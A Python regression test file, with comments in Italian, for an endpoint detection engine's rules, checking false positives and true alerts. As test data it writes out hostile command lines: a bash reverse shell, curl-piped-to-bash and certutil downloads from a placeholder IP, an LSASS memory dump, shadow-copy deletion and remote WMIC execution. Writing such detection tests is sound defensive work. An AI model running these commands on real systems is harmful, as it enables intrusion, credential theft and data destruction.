"""Regressioni dalla simulazione profonda 4.3.

Coprono i falsi positivi e il 422 trovati inviando eventi reali allo stack:
- liste oltre il limite (600 processi) devono essere troncate, non rifiutate;
- interpreti Linux su path standard senza contesto sospetto non allertano;
- `curl`/`wget` con un URL normale non sono abuso di LOLBin;
- `schtasks /change` senza cambio d'azione non e' persistenza;
- `vssadmin list shadows` non e' un credential dumper, `delete shadows` si'.
"""
from datetime import datetime, timezone

from app.api.schemas.common import EventSchema
from app.rules.rule_definitions import (
    rule_discovery_commands,
    rule_encoded_command,
    rule_known_attack_tool,
    rule_lolbin_usage,
    rule_recovery_destruction,
    rule_scheduled_task_creation,
    rule_script_interpreter_abuse,
    rule_suspicious_parent_child,
)


def ev(**kwargs) -> EventSchema:
    base = {
        "agent_id": "test-agent",
        "timestamp": datetime.now(timezone.utc),
        "event_type": "PROCESS_CREATED",
        "process_name": "unknown.exe",
    }
    base.update(kwargs)
    return EventSchema(**base)


def test_schema_clamps_processes_instead_of_rejecting():
    schema = ev(processes=[{"name": f"p{i}.exe", "pid": i} for i in range(600)])
    assert len(schema.processes) == 500
    assert "truncated" in (schema.quality or "")


def test_schema_clamps_loaded_modules():
    schema = ev(loaded_modules=[f"m{i}.dll" for i in range(300)])
    assert len(schema.loaded_modules) == 256


def test_linux_interpreter_on_system_path_without_context_is_silent():
    result = rule_script_interpreter_abuse(ev(
        process_name="bash", process_path="/usr/bin/bash",
        command_line="bash -c ls -la /var/log"))
    assert result.triggered is False


def test_linux_reverse_shell_still_alerts():
    result = rule_script_interpreter_abuse(ev(
        process_name="bash", process_path="/bin/bash",
        command_line="bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"))
    assert result.triggered is True


def test_interpreter_outside_standard_path_alerts():
    result = rule_script_interpreter_abuse(ev(
        process_name="bash", process_path="/tmp/.hidden/bash",
        command_line="bash"))
    assert result.triggered is True


def test_windows_standard_interpreter_without_context_is_silent():
    """Replay reale 2026-12-19: powershell.exe in System32 con soli
    argomenti di versione generava falsi positivi S009."""
    result = rule_script_interpreter_abuse(ev(
        process_name="powershell.exe",
        process_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        command_line='"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" -Version'))
    assert result.triggered is False


def test_windows_standard_interpreter_with_noprofile_is_silent():
    """Regressione: `-nop` matchava `-NoProfile` come sottostringa e
    segnalava S009 su PowerShell standard con -NoProfile."""
    result = rule_script_interpreter_abuse(ev(
        process_name="powershell.exe",
        process_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        command_line="powershell.exe -NoProfile -Command Get-Date"))
    assert result.triggered is False


def test_windows_standard_interpreter_with_encoded_context_alerts():
    result = rule_script_interpreter_abuse(ev(
        process_name="powershell.exe",
        process_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        command_line="powershell.exe -enc SQBuAHYAbwBrAGUALQBFAHgAcAByAGUAcwBzAGkAbwBuAA=="))
    assert result.triggered is True


def test_windows_store_pwsh_without_context_is_silent():
    """Regressione corpus operativo: pwsh Store in WindowsApps senza cmd."""
    result = rule_script_interpreter_abuse(ev(
        process_name="pwsh.exe",
        process_path=(
            r"C:\Program Files\WindowsApps\Microsoft.PowerShell_7.7.1.0_"
            r"x64__8wekyb3d8bbwe\pwsh.exe"
        ),
        command_line=None,
        quality="etw-no-command-line"))
    assert result.triggered is False


def test_windows_store_pwsh_with_encoded_context_alerts():
    result = rule_script_interpreter_abuse(ev(
        process_name="pwsh.exe",
        process_path=(
            r"C:\Program Files\WindowsApps\Microsoft.PowerShell_7.7.1.0_"
            r"x64__8wekyb3d8bbwe\pwsh.exe"
        ),
        command_line="pwsh.exe -enc SQBuAHYAbwBrAGUALQBFAHgAcAByAGUAcwBzAGkAbwBuAA=="))
    assert result.triggered is True


def test_windows_store_pwsh_lolbin_without_args_is_silent():
    result = rule_lolbin_usage(ev(
        process_name="pwsh.exe",
        process_path=(
            r"C:\Program Files\WindowsApps\Microsoft.PowerShell_7.7.1.0_"
            r"x64__8wekyb3d8bbwe\pwsh.exe"
        ),
        command_line=None,
        quality="etw-no-command-line"))
    assert result.triggered is False


def test_windows_store_pwsh_lolbin_with_suspicious_args_alerts():
    result = rule_lolbin_usage(ev(
        process_name="pwsh.exe",
        process_path=(
            r"C:\Program Files\WindowsApps\Microsoft.PowerShell_7.7.1.0_"
            r"x64__8wekyb3d8bbwe\pwsh.exe"
        ),
        command_line="pwsh.exe -EncodedCommand SQBuAHYAbwBrAGUALQBFAHgAcAByAGUAcwBzAGkAbwBuAA=="))
    assert result.triggered is True


def test_windows_user_python_install_without_context_is_silent():
    """Regressione corpus operativo: python.org per-utente senza cmd."""
    result = rule_script_interpreter_abuse(ev(
        process_name="python.exe",
        process_path=(
            r"C:\Users\dev\AppData\Local\Programs\Python\Python315\python.exe"
        ),
        command_line=None,
        quality="etw-no-command-line"))
    assert result.triggered is False


def test_windows_user_python_install_with_suspicious_context_alerts():
    result = rule_script_interpreter_abuse(ev(
        process_name="python.exe",
        process_path=(
            r"C:\Users\dev\AppData\Local\Programs\Python\Python315\python.exe"
        ),
        command_line="python.exe -c __import__('base64').b64decode('AAAA')"))
    assert result.triggered is True


def test_python_in_user_temp_still_alerts():
    result = rule_script_interpreter_abuse(ev(
        process_name="python.exe",
        process_path=r"C:\Users\dev\AppData\Local\Temp\python.exe",
        command_line=None,
        quality="etw-no-command-line"))
    assert result.triggered is True


def test_windows_program_files_node_without_context_is_silent():
    """Regressione corpus operativo: node.exe nel path standard Node.js."""
    result = rule_script_interpreter_abuse(ev(
        process_name="node.exe",
        process_path=r"C:\Program Files\nodejs\node.exe",
        command_line=None,
        quality="etw-no-command-line"))
    assert result.triggered is False


def test_node_in_user_temp_still_alerts():
    result = rule_script_interpreter_abuse(ev(
        process_name="node.exe",
        process_path=r"C:\Users\dev\AppData\Local\Temp\node.exe",
        command_line=None,
        quality="etw-no-command-line"))
    assert result.triggered is True


def test_encoded_command_ignores_x64_directory_in_process_path():
    """Regressione corpus operativo: \\x64 di un path e' un falso encoded."""
    result = rule_encoded_command(ev(
        process_name="SamSM.exe",
        process_path=(
            r"C:\Users\dev\Downloads\Game\Bin\x64\SamSM.exe"
        ),
        command_line=None,
        quality="etw-no-command-line"))
    assert result.triggered is False


def test_encoded_command_keeps_legacy_payload_after_executable():
    result = rule_encoded_command(ev(
        process_name="powershell.exe",
        process_path=(
            r"C:\Users\dev\Temp\p.ps1 -e SQBuAHYAbwBrAGEAAAA="
        ),
        command_line=None))
    assert result.triggered is True


def test_interpreter_network_telemetry_does_not_trip_process_rule():
    """Regression: node.exe loopback NETWORK_CONNECTION was an S009 FP."""
    result = rule_script_interpreter_abuse(ev(
        event_type="NETWORK_CONNECTION",
        process_name="node.exe",
        process_path=r"C:\Program Files\nodejs\node.exe",
        command_line="node server.js --host 127.0.0.1"))
    assert result.triggered is False


def test_windows_rundll32_comsvcs_dump_still_alerts():
    result = rule_script_interpreter_abuse(ev(
        process_name="rundll32.exe",
        process_path=r"C:\Windows\System32\rundll32.exe",
        command_line=r"rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump 756 C:\Temp\lsass.dmp full"))
    assert result.triggered is True


def test_wmic_os_query_is_not_known_attack_tool():
    result = rule_known_attack_tool(ev(
        process_name="WMIC.exe",
        process_path=r"C:\Windows\System32\wbem\WMIC.exe",
        command_line="wmic OS GET SystemDrive /VALUE"))
    assert result.triggered is False


def test_wmic_process_call_create_alerts():
    result = rule_known_attack_tool(ev(
        process_name="wmic.exe",
        process_path=r"C:\Windows\System32\wbem\wmic.exe",
        command_line='wmic /node:10.0.0.5 process call create "cmd.exe /c whoami"'))
    assert result.triggered is True


def test_discovery_quoted_full_path_net_user_alerts():
    result = rule_discovery_commands(ev(
        process_name="net.exe",
        process_path=r"C:\Windows\System32\net.exe",
        command_line='"C:\\Windows\\system32\\net.exe" user'))
    assert result.triggered is True


def test_discovery_quoted_whoami_user_alerts():
    result = rule_discovery_commands(ev(
        process_name="whoami.exe",
        process_path=r"C:\Windows\System32\whoami.exe",
        command_line='"C:\\windows\\system32\\whoami.exe" /user'))
    assert result.triggered is True


def test_discovery_net1_user_alerts():
    result = rule_discovery_commands(ev(
        process_name="net1.exe",
        process_path=r"C:\Windows\System32\net1.exe",
        command_line="C:\\windows\\system32\\net1 user"))
    assert result.triggered is True


def test_explorer_open_with_rundll32_is_not_parent_child_alert():
    result = rule_suspicious_parent_child(ev(
        process_name="rundll32.exe",
        process_path=r"C:\Windows\System32\rundll32.exe",
        parent_process_name="explorer.exe",
        command_line=r'"C:\\Windows\\system32\\rundll32.exe" C:\\Windows\\system32\\shell32.dll,OpenAs_RunDLL C:\\Users\\u\\Downloads\\update.msu'))
    assert result.triggered is False


def test_curl_https_is_not_lolbin_abuse():
    result = rule_lolbin_usage(ev(
        process_name="curl", process_path="/usr/bin/curl",
        command_line="curl -s https://example.com/health"))
    assert result.triggered is False


def test_curl_pipe_to_shell_is_lolbin_abuse():
    result = rule_lolbin_usage(ev(
        process_name="curl", process_path="/usr/bin/curl",
        command_line="curl -s http://203.0.113.9/i.sh | bash"))
    assert result.triggered is True


def test_certutil_urlcache_still_alerts():
    result = rule_lolbin_usage(ev(
        process_name="certutil.exe",
        process_path=r"C:\Windows\System32\certutil.exe",
        command_line="certutil.exe -urlcache -f http://203.0.113.9/a.exe C:\\Temp\\a.exe"))
    assert result.triggered is True


def test_schtasks_change_without_action_is_silent():
    result = rule_scheduled_task_creation(ev(
        process_name="schtasks.exe",
        process_path=r"C:\Windows\System32\schtasks.exe",
        command_line=r"schtasks.exe /change /tn \Microsoft\Windows\Defrag\ScheduledDefrag /disable"))
    assert result.triggered is False


def test_schtasks_change_action_alerts():
    result = rule_scheduled_task_creation(ev(
        process_name="schtasks.exe",
        process_path=r"C:\Windows\System32\schtasks.exe",
        command_line='schtasks.exe /change /tn Updater /tr "powershell -enc AAAA"'))
    assert result.triggered is True


def test_schtasks_create_alerts():
    result = rule_scheduled_task_creation(ev(
        process_name="schtasks.exe",
        process_path=r"C:\Windows\System32\schtasks.exe",
        command_line=r'schtasks.exe /create /tn Backup /tr "C:\App\backup.exe" /sc daily'))
    assert result.triggered is True


def test_vssadmin_list_is_not_an_attack_tool():
    result = rule_known_attack_tool(ev(
        process_name="vssadmin.exe",
        process_path=r"C:\Windows\System32\vssadmin.exe",
        command_line="vssadmin.exe list shadows"))
    assert result.triggered is False


def test_vssadmin_delete_shadows_is_recovery_destruction():
    result = rule_recovery_destruction(ev(
        process_name="vssadmin.exe",
        process_path=r"C:\Windows\System32\vssadmin.exe",
        command_line="vssadmin.exe delete shadows /all /quiet"))
    assert result.triggered is True


def test_explorer_spawning_cmd_is_not_suspicious_lineage():
    """Win+R, shortcut e script di login: flusso admin normale (FP misurato)."""
    result = rule_suspicious_parent_child(ev(
        parent_process_name="explorer.exe", process_name="cmd.exe",
        process_path=r"C:\Windows\System32\cmd.exe",
        command_line="cmd.exe /c dir C:\\Users\\Public"))
    assert result.triggered is False


def test_explorer_spawning_mshta_still_alerts():
    result = rule_suspicious_parent_child(ev(
        parent_process_name="explorer.exe", process_name="mshta.exe",
        process_path=r"C:\Windows\System32\mshta.exe",
        command_line="mshta.exe http://203.0.113.9/a.hta"))
    assert result.triggered is True
